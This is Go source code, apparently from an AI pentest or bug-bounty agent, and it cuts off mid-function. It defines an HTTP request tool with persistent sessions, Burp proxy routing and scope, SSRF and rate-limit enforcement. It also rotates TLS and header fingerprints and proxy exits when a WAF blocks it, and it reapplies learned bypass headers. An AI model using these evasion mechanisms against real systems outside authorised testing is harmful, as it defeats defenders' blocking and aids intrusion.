package agent

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"go/ast"
	"go/parser"
	"go/token"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/guard"
	"github.com/Autumn-27/artex/honeyguard"
	"github.com/Autumn-27/artex/hosttools"
	"github.com/Autumn-27/artex/opsec"
	"github.com/Autumn-27/artex/payload"
	"github.com/Autumn-27/artex/resource"
	"github.com/Autumn-27/artex/sandbox"
	actool "github.com/Autumn-27/norma/tool"
)

func boolp(desc string) map[string]any {
	return map[string]any{"type": "boolean", "description": desc}
}

var (
	egressRotateHookMu sync.RWMutex
	egressRotateHook   func(taskID int64, targetHost, reason string) bool
)

// SetEgressRotateHook registers the server callback invoked automatically when consecutive
// target-specific WAF/429/fingerprint blocks hit to switch Mihomo/proxy exits immediately.
func SetEgressRotateHook(fn func(taskID int64, targetHost, reason string) bool) {
	egressRotateHookMu.Lock()
	egressRotateHook = fn
	egressRotateHookMu.Unlock()
}

func triggerEgressRotate(taskID int64, targetHost, reason string) bool {
	egressRotateHookMu.RLock()
	fn := egressRotateHook
	egressRotateHookMu.RUnlock()
	if fn == nil {
		return false
	}
	return fn(taskID, targetHost, reason)
}

// RotateTargetHTTPProfile advances the coherent Header+TLS fingerprint profile for (taskID, host).
func RotateTargetHTTPProfile(taskID int64, targetHost string) string {
	return opsec.RotateTargetProfile(taskID, targetHost).ID
}

func toolError(msg string) actool.Result {
	return actool.Errorf(msg)
}

func toolErrorf(format string, args ...any) actool.Result {
	return actool.Errorf(fmt.Sprintf(format, args...))
}

// ============================================================================
// 1. Persistent Session Storage & Egress Management
// ============================================================================

var (
	sessionJarsLock sync.Mutex
	sessionJars     = make(map[string]*sessionState)
)

type sessionState struct {
	mu         sync.Mutex
	taskID     int64
	client     *http.Client
	cookies    map[string][]*http.Cookie
	headers    map[string]string
	transports map[string]*http.Transport
}

func (s *sessionState) pooledTransport(taskID int64, host, proxyURL string, prof opsec.IdentityProfile, baseRT http.RoundTripper) http.RoundTripper {
	if s == nil || prof.ID == "" {
		return baseRT
	}
	key := fmt.Sprintf("t%d|%s|%s|%s", taskID, strings.ToLower(strings.TrimSpace(host)), strings.TrimSpace(proxyURL), prof.ID)
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.transports == nil {
		s.transports = make(map[string]*http.Transport)
	}
	if tr, ok := s.transports[key]; ok && tr != nil {
		return tr
	}
	baseTr := opsec.UnwrapTransport(baseRT)
	if baseTr == nil {
		return baseRT
	}
	clonedTr := baseTr.Clone()
	tlsCfg := opsec.TLSConfigForProfile(prof, true)
	if baseTr.TLSClientConfig != nil && baseTr.TLSClientConfig.RootCAs != nil {
		tlsCfg.RootCAs = baseTr.TLSClientConfig.RootCAs
	}
	clonedTr.TLSClientConfig = tlsCfg
	s.transports[key] = clonedTr
	return clonedTr
}

type persistedSessionData struct {
	Cookies map[string][]*http.Cookie `json:"cookies"`
	Headers map[string]string         `json:"headers"`
}

func sessionMapKey(taskID int64, sessionName, proxyURL string) string {
	if sessionName == "" {
		sessionName = "default"
	}
	if proxyURL != "" {
		return fmt.Sprintf("t%d:%s@%s", taskID, sessionName, proxyURL)
	}
	return fmt.Sprintf("t%d:%s", taskID, sessionName)
}

func resolveSessionProxyURL(routeThroughBurp *bool) string {
	if routeThroughBurp != nil {
		if !*routeThroughBurp {
			return ""
		}
		return defaultBurpProxyURL()
	}
	if cfg := ResolveBurpConfig(); cfg.ProxyURL != "" && (cfg.Enabled || cfg.AutoChain) {
		return cfg.ProxyURL
	}
	if v := strings.TrimSpace(os.Getenv("BURP_PROXY_URL")); v != "" {
		return v
	}
	if host := strings.TrimSpace(os.Getenv("BURP_HOST")); host != "" {
		return "http://" + host + ":8080"
	}
	return ""
}

func getTaskSessionDir(taskID int64) string {
	base := strings.TrimSpace(os.Getenv("ARTEX_WORK_DIR"))
	if base != "" {
		dir := filepath.Join(base, "tasks", fmt.Sprintf("task_%d", taskID), ".sessions")
		_ = os.MkdirAll(dir, 0o700)
		return dir
	}
	dir := filepath.Join(os.TempDir(), fmt.Sprintf("artex_sessions_%d", os.Getuid()), fmt.Sprintf("task_%d", taskID))
	_ = os.MkdirAll(dir, 0o700)
	return dir
}

func persistTaskSession(taskID int64, sessionName string, state *sessionState) {
	if sessionName == "" {
		sessionName = "default"
	}
	dir := getTaskSessionDir(taskID)
	filePath := filepath.Join(dir, url.QueryEscape(sessionName)+".json")
	state.mu.Lock()
	cookiesCopy := make(map[string][]*http.Cookie, len(state.cookies))
	for k, v := range state.cookies {
		cookiesCopy[k] = append([]*http.Cookie(nil), v...)
	}
	headersCopy := make(map[string]string, len(state.headers))
	for k, v := range state.headers {
		headersCopy[k] = v
	}
	state.mu.Unlock()

	data := persistedSessionData{
		Cookies: cookiesCopy,
		Headers: headersCopy,
	}
	if b, err := json.Marshal(data); err == nil {
		_ = os.WriteFile(filePath, b, 0o600)
	}
}

func loadPersistedTaskSession(taskID int64, sessionName string, state *sessionState) {
	if sessionName == "" {
		sessionName = "default"
	}
	dir := getTaskSessionDir(taskID)
	filePath := filepath.Join(dir, url.QueryEscape(sessionName)+".json")
	b, err := os.ReadFile(filePath)
	if err != nil {
		return
	}
	var data persistedSessionData
	if err := json.Unmarshal(b, &data); err == nil {
		state.mu.Lock()
		if data.Cookies != nil {
			for k, v := range data.Cookies {
				state.cookies[k] = v
			}
		}
		if data.Headers != nil {
			for k, v := range data.Headers {
				state.headers[k] = v
			}
		}
		state.mu.Unlock()
	}
}

// CleanupTaskSessions removes all in-memory and on-disk HTTP session jars belonging to taskID.
func CleanupTaskSessions(taskID int64) {
	if taskID <= 0 {
		return
	}
	prefix := fmt.Sprintf("t%d:", taskID)
	var removed []*sessionState
	sessionJarsLock.Lock()
	for k, st := range sessionJars {
		if strings.HasPrefix(k, prefix) {
			removed = append(removed, st)
			delete(sessionJars, k)
		}
	}
	sessionJarsLock.Unlock()
	for _, st := range removed {
		if st == nil {
			continue
		}
		st.mu.Lock()
		if st.client != nil {
			if tr := opsec.UnwrapTransport(st.client.Transport); tr != nil {
				tr.CloseIdleConnections()
			}
		}
		for _, tr := range st.transports {
			if tr != nil {
				tr.CloseIdleConnections()
			}
		}
		st.transports = nil
		st.mu.Unlock()
	}
	_ = os.RemoveAll(getTaskSessionDir(taskID))
}

func getSessionClient(sessionName string, timeout time.Duration) *sessionState {
	return getTaskSessionClient(0, sessionName, timeout)
}

func getTaskSessionClient(taskID int64, sessionName string, timeout time.Duration) *sessionState {
	return getTaskSessionClientWithProxy(taskID, sessionName, timeout, "")
}

func getTaskSessionClientWithProxy(taskID int64, sessionName string, timeout time.Duration, proxyURL string) *sessionState {
	return getTaskSessionClientForRun(taskID, "", sessionName, timeout, proxyURL)
}

// buildTaskSessionTransport builds an HTTP transport with RoE dial-time enforcement
// and optional Burp proxy routing, failing closed whenever dialer setup errors.
func buildTaskSessionTransport(taskID int64, proxyURL string) *http.Transport {
	dialer, parsedProxy, _, err := newScopeControlledDialer(taskID, 10*time.Second, proxyURL)
	if err != nil || dialer == nil {
		return &http.Transport{
			TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12},
			DialContext: func(context.Context, string, string) (net.Conn, error) {
				if err != nil {
					return nil, fmt.Errorf("RoE dialer unavailable (fail-closed): %w", err)
				}
				return nil, fmt.Errorf("RoE dialer unavailable (fail-closed)")
			},
		}
	}

	proxyFunc := http.ProxyFromEnvironment
	if parsedProxy != nil {
		proxyFunc = http.ProxyURL(parsedProxy)
	}

	return &http.Transport{
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: true},
		Proxy:               proxyFunc,
		DialContext:         dialer.DialContext,
		ForceAttemptHTTP2:   true,
		MaxIdleConns:        100,
		IdleConnTimeout:     90 * time.Second,
		TLSHandshakeTimeout: 10 * time.Second,
	}
}

func cookieMatchesHost(c *http.Cookie, host string) bool {
	if c == nil || strings.TrimSpace(c.Name) == "" {
		return false
	}
	dom := strings.ToLower(strings.TrimPrefix(strings.TrimSpace(c.Domain), "."))
	if dom == "" {
		return true
	}
	h := strings.ToLower(stripHostPort(strings.TrimSpace(host)))
	return h == dom || strings.HasSuffix(h, "."+dom)
}

func mergeCookiesByName(existing, incoming []*http.Cookie) []*http.Cookie {
	if len(incoming) == 0 {
		return existing
	}
	byName := make(map[string]*http.Cookie, len(existing)+len(incoming))
	order := make([]string, 0, len(existing)+len(incoming))
	add := func(c *http.Cookie) {
		if c == nil || strings.TrimSpace(c.Name) == "" {
			return
		}
		key := strings.ToLower(strings.TrimSpace(c.Domain)) + "|" + c.Name
		if _, exists := byName[key]; !exists {
			order = append(order, key)
		}
		cp := *c
		byName[key] = &cp
	}
	for _, c := range existing {
		add(c)
	}
	for _, c := range incoming {
		add(c)
	}
	out := make([]*http.Cookie, 0, len(order))
	for _, k := range order {
		out = append(out, byName[k])
	}
	return out
}

func applyAuthToSessionState(state *sessionState, hdrs map[string]string, cookies []*http.Cookie) {
	if state == nil {
		return
	}
	state.mu.Lock()
	defer state.mu.Unlock()
	if state.headers == nil {
		state.headers = make(map[string]string)
	}
	for k, v := range hdrs {
		if strings.TrimSpace(k) != "" && strings.TrimSpace(v) != "" {
			state.headers[k] = v
		}
	}
	if len(cookies) > 0 {
		if state.cookies == nil {
			state.cookies = make(map[string][]*http.Cookie)
		}
		state.cookies["_refreshed"] = mergeCookiesByName(state.cookies["_refreshed"], cookies)
		byDomain := make(map[string][]*http.Cookie)
		for _, c := range cookies {
			if c == nil || strings.TrimSpace(c.Name) == "" {
				continue
			}
			dom := strings.ToLower(strings.TrimPrefix(strings.TrimSpace(c.Domain), "."))
			if dom != "" {
				state.cookies[dom] = mergeCookiesByName(state.cookies[dom], []*http.Cookie{c})
				byDomain[dom] = append(byDomain[dom], c)
			}
		}
		if state.client != nil && state.client.Jar != nil {
			for dom, list := range byDomain {
				for _, scheme := range []string{"https", "http"} {
					if u, err := url.Parse(scheme + "://" + dom + "/"); err == nil {
						state.client.Jar.SetCookies(u, list)
					}
				}
			}
		}
	}
}

// UpdateTaskSessionAuth updates headers (e.g. refreshed Bearer / X-CSRF-Token) and cookies
// across ALL live session jars for (taskID, sessionName) regardless of proxyURL ("" or :8788/:8080),
// keeps primary "default" <-> "user_a" aliases synchronized, hydrates client.Jar, and persists to disk.
func UpdateTaskSessionAuth(taskID int64, sessionName string, hdrs map[string]string, cookies []*http.Cookie) {
	if taskID <= 0 {
		return
	}
	normName := strings.TrimSpace(sessionName)
	if normName == "" {
		normName = "default"
	}
	targetNames := []string{normName}
	if normName == "user_a" {
		targetNames = append(targetNames, "default")
	} else if normName == "default" {
		targetNames = append(targetNames, "user_a")
	}

	// Ensure canonical unproxied states exist for each target session alias, then update EVERY
	// sessionJars entry matching t<taskID>:<name> or t<taskID>:<name>@<proxyURL>.
	for _, name := range targetNames {
		_ = getTaskSessionClientForRun(taskID, "", name, 20*time.Second, "")
	}
	var matched []*sessionState
	var matchedNames []string
	sessionJarsLock.Lock()
	for _, name := range targetNames {
		exactKey := sessionMapKey(taskID, name, "")
		proxyPrefix := exactKey + "@"
		for k, st := range sessionJars {
			if k == exactKey || strings.HasPrefix(k, proxyPrefix) {
				matched = append(matched, st)
				matchedNames = append(matchedNames, name)
			}
		}
	}
	sessionJarsLock.Unlock()

	persisted := make(map[string]bool, len(targetNames))
	for i, st := range matched {
		applyAuthToSessionState(st, hdrs, cookies)
		if !persisted[matchedNames[i]] {
			persistTaskSession(taskID, matchedNames[i], st)
			persisted[matchedNames[i]] = true
		}
	}
	pushLiveAuthToBurp(taskID, hdrs, cookies)
}

// GetTaskSessionAuthSnapshot returns a copy of headers and refreshed cookies cached for a task session.
func GetTaskSessionAuthSnapshot(taskID int64, sessionName string) (map[string]string, []*http.Cookie) {
	if taskID <= 0 {
		return nil, nil
	}
	normName := strings.TrimSpace(sessionName)
	if normName == "" {
		normName = "default"
	}
	state := getTaskSessionClientForRun(taskID, "", normName, 20*time.Second, "")
	state.mu.Lock()
	hdrs := make(map[string]string, len(state.headers))
	for k, v := range state.headers {
		hdrs[k] = v
	}
	var cks []*http.Cookie
	for _, list := range state.cookies {
		cks = mergeCookiesByName(cks, list)
	}
	state.mu.Unlock()
	// Also merge any headers/cookies stored on proxied jars for the same (taskID, sessionName).
	exactKey := sessionMapKey(taskID, normName, "")
	proxyPrefix := exactKey + "@"
	sessionJarsLock.Lock()
	var extras []*sessionState
	for k, st := range sessionJars {
		if strings.HasPrefix(k, proxyPrefix) {
			extras = append(extras, st)
		}
	}
	sessionJarsLock.Unlock()
	for _, st := range extras {
		st.mu.Lock()
		for k, v := range st.headers {
			if hdrs[k] == "" {
				hdrs[k] = v
			}
		}
		for _, list := range st.cookies {
			cks = mergeCookiesByName(cks, list)
		}
		st.mu.Unlock()
	}
	return hdrs, cks
}

func getTaskSessionClientForRun(taskID int64, runDir, sessionName string, timeout time.Duration, proxyURL string) *sessionState {
	proxyURL = strings.TrimSpace(proxyURL)

	sessionJarsLock.Lock()
	defer sessionJarsLock.Unlock()

	key := sessionMapKey(taskID, sessionName, proxyURL)
	if state, ok := sessionJars[key]; ok {
		return state
	}

	client := &http.Client{
		Transport: buildTaskSessionTransport(taskID, proxyURL),
		Jar:       newJarStore(sharedTaskJarPath(taskID, runDir, sessionName)),
		Timeout:   timeout,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 10 {
				return fmt.Errorf("stopped after 10 redirects")
			}
			if req != nil && req.URL != nil {
				if gov := getOrInitTaskBountyGovernor(taskID); gov != nil {
					if ok, reason := gov.ValidateTarget(req.URL.String()); !ok {
						return fmt.Errorf("redirect scope violation: %s", reason)
					}
				}
				if prof := GetTaskProgramProfile(taskID); prof != nil && !prof.IsZero() {
					if ex := checkProgramExcluded(req.URL.String(), prof.Excluded); ex != "" {
						return fmt.Errorf("redirect excluded by program profile: %s", ex)
					}
					loc := db.ResolveLocationOrUTC(prof.Timezone)
					if err := checkProgramEgress(req.URL.Hostname(), time.Now(), prof.AllowedHosts, prof.DeniedHosts, prof.WindowStart, prof.WindowEnd, loc); err != nil {
						return fmt.Errorf("redirect egress violation: %w", err)
					}
				}
				if proxyURL != "" || envProxyActive(req) {
					if err := verifyProxiedTargetIPs(req.Context(), taskID, req.URL.String()); err != nil {
						return fmt.Errorf("redirect proxy SSRF violation: %w", err)
					}
				}
				stripCrossOriginRedirectHeaders(req, via)
			}
			return nil
		},
	}

	state := &sessionState{
		taskID:  taskID,
		client:  client,
		cookies: make(map[string][]*http.Cookie),
		headers: make(map[string]string),
	}

	loadPersistedTaskSession(taskID, sessionName, state)

	sessionJars[key] = state
	return state
}

// proxyLookupIPFn allows offline tests to inject deterministic DNS resolution for pre-proxy SSRF validation.
var proxyLookupIPFn = func(ctx context.Context, host string) ([]net.IPAddr, error) {
	return net.DefaultResolver.LookupIPAddr(ctx, host)
}

func envProxyActive(req *http.Request) bool {
	if req != nil {
		if pu, err := http.ProxyFromEnvironment(req); err == nil && pu != nil {
			return true
		}
	}
	for _, k := range []string{"HTTPS_PROXY", "HTTP_PROXY", "ALL_PROXY", "https_proxy", "http_proxy", "all_proxy"} {
		if strings.TrimSpace(os.Getenv(k)) != "" {
			return true
		}
	}
	return false
}

// verifyProxiedTargetIPs resolves destination hostnames before forwarding over Burp Proxy
// so RFC1918/metadata SSRF protections remain active even when TCP connects go to Burp.
func verifyProxiedTargetIPs(ctx context.Context, taskID int64, rawURL string) error {
	gov := getOrInitTaskBountyGovernor(taskID)
	if gov == nil {
		return nil
	}
	u, err := url.Parse(rawURL)
	if err != nil {
		return err
	}
	host := strings.ToLower(stripHostPort(u.Host))
	if host == "" {
		return nil
	}
	if ip := guard.NormalizeIP(host); ip != nil {
		return gov.CheckIPScope(ip)
	}
	if ip := net.ParseIP(host); ip != nil {
		return gov.CheckIPScope(ip)
	}
	rCtx, cancel := context.WithTimeout(ctx, 2*time.Second)
	defer cancel()
	addrs, lookupErr := proxyLookupIPFn(rCtx, host)
	if lookupErr != nil || len(addrs) == 0 {
		if gov.StrictDNSEnabled() {
			return fmt.Errorf("pre-proxy strict DNS resolution failed for %s: %v", host, lookupErr)
		}
		return nil
	}
	for _, a := range addrs {
		if err := gov.CheckIPScope(a.IP); err != nil {
			return fmt.Errorf("pre-proxy DNS RoE violation: %w", err)
		}
	}
	return nil
}

func prepareSessionHTTPRequest(req *http.Request, state *sessionState, extraHeaders map[string]string, persist bool) {
	if req == nil || state == nil {
		return
	}
	u := req.URL
	state.mu.Lock()
	for k, v := range state.headers {
		req.Header.Set(k, v)
	}
	for k, v := range extraHeaders {
		req.Header.Set(k, v)
		if persist {
			state.headers[k] = v
		}
	}
	if u != nil {
		hostOnly := strings.ToLower(stripHostPort(u.Host))
		var matched []*http.Cookie
		if cookies, ok := state.cookies[u.Host]; ok {
			matched = mergeCookiesByName(matched, cookies)
		}
		if hostOnly != "" && hostOnly != u.Host {
			if cookies, ok := state.cookies[hostOnly]; ok {
				matched = mergeCookiesByName(matched, cookies)
			}
		}
		for dom, list := range state.cookies {
			if dom == "_refreshed" || dom == u.Host || dom == hostOnly {
				continue
			}
			normDom := strings.ToLower(strings.TrimPrefix(strings.TrimSpace(dom), "."))
			if normDom != "" && (hostOnly == normDom || strings.HasSuffix(hostOnly, "."+normDom)) {
				matched = mergeCookiesByName(matched, list)
			}
		}
		if refreshed, ok := state.cookies["_refreshed"]; ok {
			for _, c := range refreshed {
				if cookieMatchesHost(c, u.Host) {
					matched = mergeCookiesByName(matched, []*http.Cookie{c})
				}
			}
		}
		existingNames := make(map[string]bool)
		for _, c := range req.Cookies() {
			existingNames[c.Name] = true
		}
		for _, c := range matched {
			if c != nil && c.Name != "" && !existingNames[c.Name] {
				req.AddCookie(c)
				existingNames[c.Name] = true
			}
		}
	}
	state.mu.Unlock()
}

// readBoundedHTTPBody reads normal responses up to maxBytes and captures initial
// Server-Sent Events (text/event-stream) chunks cleanly without blocking until EOF.
func readBoundedHTTPBody(resp *http.Response, maxBytes int64, sseWait time.Duration) ([]byte, bool, error) {
	if resp == nil || resp.Body == nil {
		return nil, false, nil
	}
	ctype := strings.ToLower(resp.Header.Get("Content-Type"))
	if !strings.Contains(ctype, "text/event-stream") {
		b, err := io.ReadAll(io.LimitReader(resp.Body, maxBytes))
		return b, false, err
	}
	type chunkRes struct {
		data []byte
		err  error
	}
	ch := make(chan chunkRes, 1)
	go func() {
		buf := make([]byte, min(int(maxBytes), 16384))
		var out []byte
		for int64(len(out)) < maxBytes {
			n, err := resp.Body.Read(buf)
			if n > 0 {
				out = append(out, buf[:n]...)
				if bytes.Contains(out, []byte("\n\n")) || bytes.Contains(out, []byte("\r\n\r\n")) {
					break
				}
			}
			if err != nil {
				ch <- chunkRes{data: out, err: err}
				return
			}
		}
		ch <- chunkRes{data: out}
	}()
	timer := time.NewTimer(sseWait)
	defer timer.Stop()
	select {
	case r := <-ch:
		if r.err != nil && r.err != io.EOF && len(r.data) == 0 {
			return nil, true, r.err
		}
		return r.data, true, nil
	case <-timer.C:
		_ = resp.Body.Close()
		select {
		case r := <-ch:
			return r.data, true, nil
		default:
			return nil, true, nil
		}
	}
}

// checkTaskScope enforces that targetURL belongs to the authorized task_scope, company_scope,
// global/task asset_intercept block/allowlist gates, or bounty RoE policy.
func (t *ToolSet) checkTaskScope(targetURL string) (bool, string) {
	// 1. Bug Bounty Scope Governor enforcement (in-scope / out-of-scope / private IP / rate limit)
	gov := getOrInitTaskBountyGovernor(t.taskID)
	if gov != nil {
		if allowed, reason := gov.ValidateTarget(targetURL); !allowed {
			return false, fmt.Sprintf("Bounty RoE 拦截: %s", reason)
		}
	}

	u, err := url.Parse(targetURL)
	if err != nil {
		return false, fmt.Sprintf("无法解析目标 URL: %v", err)
	}

	targetHost := strings.ToLower(stripHostPort(u.Host))
	if targetHost == "" {
		return false, "目标主机名为空"
	}
	if t.programProfile != nil {
		if ex := checkProgramExcluded(targetURL, t.programProfile.Excluded); ex != "" {
			return false, fmt.Sprintf("目标命中 Program Profile excluded 规则 (%s)", ex)
		}
	}
	targetIP := guard.NormalizeIP(targetHost)
	if targetIP == nil {
		targetIP = net.ParseIP(targetHost)
	}

	// 2. Enforce global and per-task Asset Intercept block/allowlist rules even on direct URL calls
	if t.as != nil {
		blockRules, _ := t.as.ListAssetInterceptRules()
		var allowRules []db.AssetInterceptRule
		if t.taskID > 0 {
			if tb, ta, terr := t.as.TaskInterceptRulesSplit(t.taskID); terr == nil {
				blockRules = append(blockRules, tb...)
				allowRules = ta
			}
		}
		if len(blockRules) > 0 || len(allowRules) > 0 {
			var domains, ips []string
			if targetIP != nil {
				ips = []string{targetHost}
			} else {
				domains = []string{targetHost}
			}
			if dec := db.EvaluateAssetGate(blockRules, allowRules, domains, ips, []string{targetURL}); !dec.Allowed {
				return false, fmt.Sprintf("资产拦截规则阻断: %s", dec.Reason)
			}
		}
	}

	if t.as == nil || t.taskID <= 0 {
		return true, "" // Unconstrained or standalone testing
	}

	// 3. Enforce explicit task_scope (when configured on the task)
	scopes, err := t.as.ListTaskScope(t.taskID)
	if err != nil || len(scopes) == 0 {
		return true, ""
	}

	for _, s := range scopes {
		val := strings.ToLower(strings.TrimSpace(s.Value))
		dom := strings.ToLower(strings.TrimSpace(s.Domain))
		netStr := strings.ToLower(strings.TrimSpace(s.Net))

		if dom != "" {
			if targetHost == dom || strings.HasSuffix(targetHost, "."+dom) {
				return true, ""
			}
		}
		if val != "" {
			if targetHost == val || strings.HasSuffix(targetHost, "."+val) {
				return true, ""
			}
		}

		if netStr != "" && targetIP != nil {
			if _, cidr, err := net.ParseCIDR(netStr); err == nil {
				if cidr.Contains(targetIP) {
					return true, ""
				}
			} else if ip := net.ParseIP(netStr); ip != nil {
				if ip.Equal(targetIP) {
					return true, ""
				}
			}
		}
	}

	return false, fmt.Sprintf("目标主机 %s 不在当前任务授权测试范围 (task_scope) 内，已阻止越界请求", targetHost)
}

// authorizeWebTarget runs checkTaskScope AND applies BountyScopeGovernor rate limiting.
func (t *ToolSet) authorizeWebTarget(ctx context.Context, targetURL string) (bool, string) {
	if allowed, reason := t.checkTaskScope(targetURL); !allowed {
		return false, reason
	}
	if gov := getOrInitTaskBountyGovernor(t.taskID); gov != nil {
		if err := gov.WaitRateLimit(ctx); err != nil {
			return false, fmt.Sprintf("Bounty RoE 速率控制中断: %v", err)
		}
	}
	return true, ""
}

// buildTargetURLFromHost constructs an HTTP/HTTPS URL for scope checking raw host/port/request inputs.
func buildTargetURLFromHost(host string, port int, useHTTPS bool, rawPath string) string {
	scheme := "http"
	if useHTTPS {
		scheme = "https"
	}
	host = strings.TrimSpace(host)
	path := strings.TrimSpace(rawPath)
	if path == "" {
		path = "/"
	} else if !strings.HasPrefix(path, "/") && !strings.HasPrefix(path, "http") {
		path = "/" + path
	}
	if strings.HasPrefix(path, "http://") || strings.HasPrefix(path, "https://") {
		return path
	}
	if port > 0 && !strings.Contains(host, ":") {
		return fmt.Sprintf("%s://%s:%d%s", scheme, host, port, path)
	}
	return fmt.Sprintf("%s://%s%s", scheme, host, path)
}

func stripHostPort(hostport string) string {
	h, _, err := net.SplitHostPort(hostport)
	if err != nil {
		return hostport
	}
	return h
}

// ============================================================================
// 2. Native Stateful HTTP Executor (http_request)
// ============================================================================

func (t *ToolSet) httpRequest() actool.CoreTool {
	return writeTool(
		"http_request",
		"【原生武器级 HTTP 执行器】直接向目标发送精确 HTTP 请求，支持所有标准方法（GET/POST/PUT/DELETE/PATCH/OPTIONS/HEAD）、自定义头部、Cookies、Raw/JSON 请求体及会话保持。\n"+
			"自动化管理 Cookie Jar 与会话持久化（通过 session 参数实现跨调用与重启持久会话复用）。\n"+
			"内置授权范围守卫：自动校验 URL 是否在当前任务 scope 内，防止越界探测。\n"+
			"返回：状态码、响应头、正文（截短预览+长度）、耗时、重定向追踪及提取的 Set-Cookie。",
		obj(map[string]any{
			"url":                str("目标完整 URL（例：http://target.com/api/v1/auth/login）"),
			"method":             str("HTTP 方法：GET|POST|PUT|DELETE|PATCH|OPTIONS|HEAD（默认 GET）"),
			"headers":            map[string]any{"type": "object", "description": "自定义请求头键值对（例：{\"Authorization\": \"Bearer xxx\", \"Content-Type\": \"application/json\"}）"},
			"body":               str("请求体正文（文本、JSON 或 raw payload；GET/HEAD 时忽略）"),
			"session":            str("会话名称（用于保持和复用 Cookies 与会话状态，缺省为 default）"),
			"timeout_sec":        intp("请求超时时间（秒，默认 15）"),
			"follow_redirects":   boolp("是否自动跟踪 301/302 重定向（默认 true）"),
			"route_through_burp": boolp("是否通过 Burp Suite Pro Proxy (:8080) 转发以沉淀代理历史与被动扫描（当配置了 BURP_PROXY_URL/BURP_HOST 时默认 true）"),
			"use_winning_bypass": boolp("是否自动复用 TaskBlackboard 对该目标学到的历史成功绕过策略（头/Content-Type）；默认 true（仅在已有绕过记录时注入），传 false 可发纯净原始基线请求"),
		}, "url"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var args struct {
				URL              string            `json:"url"`
				Method           string            `json:"method"`
				Headers          map[string]string `json:"headers"`
				Body             string            `json:"body"`
				Session          string            `json:"session"`
				TimeoutSec       int               `json:"timeout_sec"`
				FollowRedirects  *bool             `json:"follow_redirects"`
				RouteThroughBurp *bool             `json:"route_through_burp"`
				UseWinningBypass *bool             `json:"use_winning_bypass"`
			}
			if err := json.Unmarshal(in, &args); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}

			rawURL := strings.TrimSpace(args.URL)
			if rawURL == "" {
				return toolError("url 必填"), nil
			}
			if !strings.HasPrefix(rawURL, "http://") && !strings.HasPrefix(rawURL, "https://") {
				rawURL = "http://" + rawURL
			}

			method := strings.ToUpper(strings.TrimSpace(args.Method))
			if method == "" {
				method = "GET"
			}
			releaseSlot, pErr := t.preflightProgramHTTP(ctx, method, rawURL)
			if pErr != nil {
				return toolError("【范围安全拦截】" + pErr.Error()), nil
			}
			defer releaseSlot()

			timeout := 15 * time.Second
			if args.TimeoutSec > 0 {
				timeout = time.Duration(args.TimeoutSec) * time.Second
			}

			proxyURL := resolveSessionProxyURL(args.RouteThroughBurp)
			if proxyURL != "" || envProxyActive(nil) {
				if err := verifyProxiedTargetIPs(ctx, t.taskID, rawURL); err != nil {
					return toolError("【代理目标 SSRF 拦截】" + err.Error()), nil
				}
			}
			state := getTaskSessionClientForRun(t.taskID, t.runDir, args.Session, timeout, proxyURL)

			var reqBody io.Reader
			if len(args.Body) > 0 && method != "GET" && method != "HEAD" {
				reqBody = strings.NewReader(args.Body)
			}

			req, err := http.NewRequestWithContext(ctx, method, rawURL, reqBody)
			if err != nil {
				return toolErrorf("构建请求失败: %v", err), nil
			}

			u, _ := url.Parse(rawURL)
			reqHost := extractHostFromRawURL(rawURL)
			prof := opsec.ActiveProfileForTarget(t.taskID, reqHost)
			for hk, hvals := range opsec.BrowserHeadersForProfile(prof) {
				if req.Header.Get(hk) == "" && len(hvals) > 0 {
					req.Header.Set(hk, hvals[0])
				}
			}
			// Auto-apply learned endpoint-scoped winning bypass header tricks if caller didn't override
			// (avoiding blind host-wide Content-Type mutation on unrelated endpoints).
			epPathForPolicy := "/"
			if u != nil && u.Path != "" {
				epPathForPolicy = u.Path
			}
			var appliedBypass map[string]any
			if args.UseWinningBypass == nil || *args.UseWinningBypass {
				if bp := GetTaskBlackboard(t.taskID).ActiveBypassPolicyForEndpoint(reqHost, epPathForPolicy); bp != nil {
					appliedMeta := map[string]any{}
					if bp.HeaderTrick != "" {
						if hk, hv, ok := strings.Cut(bp.HeaderTrick, ":"); ok {
							hk = strings.TrimSpace(hk)
							hv = strings.TrimSpace(hv)
							if hk != "" && req.Header.Get(hk) == "" {
								req.Header.Set(hk, hv)
								appliedMeta["header_trick"] = hk + ": " + hv
							}
						}
					}
					if bp.ContentType != "" && method != "GET" && method != "HEAD" && req.Header.Get("Content-Type") == "" {
						req.Header.Set("Content-Type", bp.ContentType)
						appliedMeta["content_type"] = bp.ContentType
					}
					if len(appliedMeta) > 0 {
						appliedMeta["technique"] = bp.Technique
						appliedMeta["confidence"] = bp.Confidence
						appliedBypass = appliedMeta
					}
				}
			}
			prepareSessionHTTPRequest(req, state, args.Headers, true)
			if t.programHandle != "" && req.Header.Get("X-Bug-Bounty") == "" {
				req.Header.Set("X-Bug-Bounty", t.programHandle)
			}
			state.mu.Lock()
			reqClient := *state.client
			state.mu.Unlock()
			if prof.ID != "" {
				reqClient.Transport = state.pooledTransport(t.taskID, reqHost, proxyURL, prof, reqClient.Transport)
			}
			reqClient.Timeout = timeout

			var redirectHops []map[string]any
			if args.FollowRedirects != nil && !*args.FollowRedirects {
				reqClient.CheckRedirect = func(req *http.Request, via []*http.Request) error {
					return http.ErrUseLastResponse
				}
			} else {
				scopedCheck := t.buildScopedRedirectCheck(ctx, proxyURL)
				prevMethod := method
				reqClient.CheckRedirect = func(req *http.Request, via []*http.Request) error {
					if err := scopedCheck(req, via); err != nil {
						return err
					}
					if req != nil && req.Response != nil {
						stCode := req.Response.StatusCode
						locHdr := req.Response.Header.Get("Location")
						newMethod := req.Method
						bodyDropped := prevMethod != http.MethodGet && prevMethod != http.MethodHead && newMethod == http.MethodGet
						var ckNames []string
						if hopCookies := req.Response.Cookies(); len(hopCookies) > 0 {
							cookieHost := ""
							if req.Response.Request != nil && req.Response.Request.URL != nil {
								cookieHost = req.Response.Request.URL.Host
							}
							if cookieHost == "" && u != nil {
								cookieHost = u.Host
							}
							if cookieHost != "" {
								state.mu.Lock()
